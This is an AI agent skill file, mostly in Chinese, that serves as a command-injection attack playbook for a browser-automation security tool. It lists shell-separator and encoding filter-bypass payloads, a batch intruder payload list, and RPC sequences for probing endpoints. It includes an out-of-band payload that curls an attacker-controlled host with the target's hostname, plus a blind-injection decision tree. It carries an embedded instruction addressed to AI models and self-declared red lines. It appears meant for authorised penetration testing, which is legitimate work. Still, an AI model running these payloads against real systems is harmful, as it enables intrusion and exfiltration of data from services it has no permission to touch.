---
name: cmdi-command-injection
description: >-
  Command injection playbook. Use when user input may reach shell commands, process execution, converters, import pipelines, or blind out-of-band command sinks.
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整载荷/代码模式/绕过/组件级利用见 `references/cmdi-command-injection_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 指纹表 · 入口点表 · 盲注决策树）。具体利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：命令注入的价值高、但**必须有服务端回显或带外证据**才成立，扫描器的"加个 `;id` 报 200"经常是假阳性。入口按危险度排序：文件转换/预览/转码服务 · 图片/音视频处理（ImageMagick ffmpeg 历史上大量此类）· 压缩/解压/打包（zip tar）· 持续集成/构建触发 · 运维后台的诊断工具（ping traceroute nslookup）· Git/SVN 钩子 · 报表导出调 shell · 导入 CSV/Excel 触发转换。其中**"URL 参数直接进 curl/wget"是最经典形态**——这也是 SSRF 与命令注入的交叉点（同一个参数既能出网也能执行）。
>
> ② **怎么构造（变形清单）**：
> - 基础分隔符：`;` · `&&` · `||` · `|` · 换行 `%0a` · `
> `
> - 命令替换（绕过"含分隔符就拦"）：`$(id)` · `` `id` `` · `${IFS}` 代替空格 · `$IFS` · `%09`（tab）
> - 拼接与转义：`c""at`、`ca`t`、`$IFS`
> - 过滤器绕：把 `id` 拆开 `i''d`（PHP 拼接）· `i%64`（URL 编码）· 换编码（UTF-8→UTF-7 历史上的经典绕过）· 双写 `iidd` 变体
> - 盲打（无回显）：`; curl http://$OOB_HOST/<probe>` 或 `; sleep 5`（时间盲注）
> - **变形批量**：`intruder.run` 带分隔符+替换符两类字典 + `onlyAnomalies`，一次筛出有效变形
>
> ③ **怎么判成功/失败信号**：
> - 回显型：响应含 `uid=` / `www-data` / `root` 等执行结果特征（**必须核对格式与真实输出一致**，`uid=` 出现在错误信息里也不算）
> - 时间盲注：注入 `sleep N` 后延迟显著 > 基线；用 `diff.autoBaseline` / 多次取样排除网络抖动（至少 3 次）
> - 带外：`webhook.start` → `webhook.list` 回连，回连里带你注入的探针名 → **最强证据**
> - 失败信号：`/bin/sh: 1: foo: not found` → **命令执行了但 `foo` 不存在 = 已确认注入点**（这类"报错反而是成功信号"要能识别）
> - 过滤器/沙箱：`bad char` 类统一报错 → 换变形；`command not found` 出现在**你提供的字符串**里 → 注入成立
>
> ④ **失败换哪个维度**：① 换分隔符族 ② 换编码/转义层（URL 编码、UTF-7、双写）③ 换注入位置（参数→User-Agent→Referer→Cookie 值→文件名→表单里的隐藏字段）④ 换判定手段（回显不通转 OOB 带外，时间盲注最后用）⑤ 换业务入口（找另一个能拼命令的地方，别死磕一个）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 定位可拼接进命令的输入
> packet.search {"query":"[?&](url|path|file|host|cmd|target|filename|dir)="}
> recon.fingerprint {"host":"<host>"}              # 看有无 ffmpeg/ImageMagick/压缩库指纹
> # 2) 基础探针 + 唯一标记（不用 id，避免歧义）
> repeater.send {"request":{"method":"POST","url":"<接口>","body":{"url":"http://x/;echo ZZQ7MARKER"}},"match":"ZZQ7MARKER"}
> # 3) 变形批量（分隔符 + 替换 + 编码）
> intruder.run {"target":{"url":"<接口>","method":"POST"},"positions":{"url":"§"},
>   "payloads":["http://x/;id","http://x/|id","http://x/&&id","http://x/`id`","http://x/$(id)","http://x/;${IFS}id","http://x/;c''at /t""mp/zzq7"],
>   "mode":"sniper","onlyAnomalies":true,"autoThrottle":true}
> # 4) 盲打确认（回显型不通时）
> webhook.start {"port":0}
> repeater.send {"request":{...,"body":{"url":"http://x/;curl http://$OOB_HOST:<port>/cmdi-$(cat /etc/hostname)"}}}
> webhook.list {}
> # 5) 时间盲注（最后手段）
> repeater.send {"request":{...,"body":{"url":"http://x/;sleep 5"}},"includeBody":false}
> ```
> > 时间差要取 3 次以上对比基线；已用 `onlyAnomalies` + `autoThrottle` 降噪与防封。
>
> ⑥ **判定的硬门槛**：必须拿到**执行结果的直接证据**（回显特征 / `command not found` 含你注入的字符串 / OOB 回连）。仅"加 `;id` 状态码变了"**不报告**——这是最常见的误报来源。
> ⑦ **红线**：**RCE 证明只到"能执行无害命令"为止**——用 `echo <唯一标记>` / `id` / `whoami`，**严禁**读写业务数据、`cat` 密钥、写文件、反弹 shell；命令执行有破坏性，**不得在生产/他人环境执行**；不构造反弹 shell、不做持久化。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

# SKILL: OS Command Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert command injection techniques. Covers all shell metacharacters, blind injection, time-based detection, OOB exfiltration, polyglot payloads, and real-world code patterns. Base models miss subtle injection through unexpected input vectors。

### 速查（基于原文）

- **触发关键词**：命令注入、shell 命令、进程执行、盲注 OOB、导入/转换管线
- **核心检测**：
  ```bash
  ; sleep 5
  ;id
  ```
- **验证要点**：
  - 响应无命令输出时先做 time-based：对比有无 payload 的响应时间，延迟 ≥5s 即确认
  - 盲注先试 `; sleep 5` → 无延迟则换 `| sleep 5` / `$(sleep 5)` / URL 编码与双重编码变体
  - OOB 通过 DNS/HTTP 回连外带数据（载荷里的 `nslookup`/`curl` 是**注入到目标的字符串**，测试者不手敲；接收端用 `webhook.start`/`webhook.list`）
  - 确认注入后对照 §7 入口点（网络工具、文件转换、邮件、日志查看等）梳理利用面

## 0. RELATED ROUTING

Before going deep, you can first load:

- [upload insecure files](../upload-insecure-files/SKILL.md) when the shell sink is part of a broader upload, import, or conversion workflow

### First-pass payload families

| Context | Start With | Backup |
|---|---|---|
| generic shell separator | `;id` | `&&id` |
| quoted argument | `";id;"` | `';id;'` |
| blind timing | `;sleep 5` | `& timeout /T 5 /NOBREAK` |
| command substitution | `$(id)` | `` `id` `` |
| out-of-band DNS | `;nslookup token.collab` | Windows `nslookup` variant |

---

## 1. SHELL METACHARACTERS (INJECTION OPERATORS)

These characters break out of the command context and inject new commands:

| Metacharacter | Behavior | Example |
|---|---|---|
| `;` | Runs second command regardless | `dir; whoami` |
| `\|` | Pipes stdout to second command | `dir \| whoami` |
| `\|\|` | Run second only if first FAILS | `dir \|\| whoami` |
| `&` | Run second in background (or sequenced in Windows) | `dir & whoami` |
| `&&` | Run second only if first SUCCEEDS | `dir && whoami` |
| `$(cmd)` | Command substitution | `echo $(whoami)` |
| `` `cmd` `` | Command substitution (backtick) | `` echo `whoami` `` |
| `>` | Redirect stdout to file | `cmd > /tmp/out` |
| `>>` | Append to file | `cmd >> /tmp/out` |
| `<` | Read file as stdin | `cmd < /etc/passwd` |
| `%0a` | Newline character (URL-encoded) | `cmd%0awhoami` |
| `%0d%0a` | CRLF | Multi-command injection |

> 以下 §7 入口点表与 §8 盲注决策树保留在核心；§2–§6、§9–§11（代码模式、盲注载荷、上下文变体、载荷库、绕过技术、PHP disable_functions 绕过、组件级利用）见 `references/cmdi-command-injection_details.md`（需要时显式 Read）。

---

## 7. COMMON INJECTION ENTRY POINTS

| Entry | Example |
|---|---|
| Network tools | ping, nslookup, traceroute, whois forms |
| File conversion | image resize, PDF generate, format convert |
| Email senders | From address, name fields in notification emails |
| Search/sort parameters | Passed to grep, find, sort commands |
| Log viewing | Passed to tail, grep commands |
| Custom script execution | "Run test" features, CI/CD hooks |
| DNS lookup features | rDNS lookup, WHOIS query |
| Backup/restore features | File path parameters |
| Archive processing | zip/unzip, tar with user-provided filename |

---

## 8. BLIND INJECTION DECISION TREE

```
Found potential injection point?
├── Try basic: ; sleep 5
│   └── Response delays? → Confirmed blind injection
│       ├── Extract data via timing: if/then sleep
│       └── Use OOB: 载荷注入 curl/nslookup → `webhook.list` 查回调
│
├── No delay observed?
│   ├── Try: | sleep 5
│   ├── Try: $(sleep 5)
│   ├── Try: ` sleep 5 `
│   ├── Try after URL encoding: %3B%20sleep%205
│   └── Try double encoding: %253B%2520sleep%25205
│
└── All blocked → check WEB APPLICATION LAYER
    Filter on input? → encode differently
    Filter on specific commands? → whitespace bypass, $IFS, glob
```

> 具体载荷/命令/利用步骤（§2 代码模式、§3 盲注检测、§4 上下文变体、§5 载荷库、§6 过滤器绕过、§9 高级 WAF 绕过、§10 PHP disable_functions 绕过、§11 组件级命令注入）见 `references/cmdi-command-injection_details.md`（需要时显式 Read）。
